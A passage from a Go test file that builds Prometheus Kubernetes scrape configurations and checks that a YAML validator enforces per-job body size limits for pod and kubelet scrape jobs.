			"    bearer_token_file: " + serviceAccountTokenFile + "\n    tls_config:\n      ca_file: " + serviceAccountCAFile + "\n" +
			"    kubernetes_sd_configs:\n      - role: node\n    relabel_configs:\n      - target_label: __address__\n        replacement: kubernetes.default.svc:443\n" +
			"      - source_labels: [__meta_kubernetes_node_name]\n        regex: (.+)\n        target_label: __metrics_path__\n        replacement: /api/v1/nodes/$1/proxy/metrics/cadvisor\n"
	}
	if err := validatePushedYAML(podJob("16MiB")); err != nil {
		t.Fatalf("pod job at 16MiB refused: %v", err)
	}
	if validatePushedYAML(podJob("32MiB")) == nil {
		t.Fatal("a discovered target must not get the kubelet bound")
	}
	if err := validatePushedYAML(kubeletJob("64MiB")); err != nil {
		t.Fatalf("kubelet job at 64MiB refused: %v", err)
	}
	if validatePushedYAML(kubeletJob("65MiB")) == nil {
		t.Fatal("the kubelet bound is the client's 64 MiB cap")
	}
}
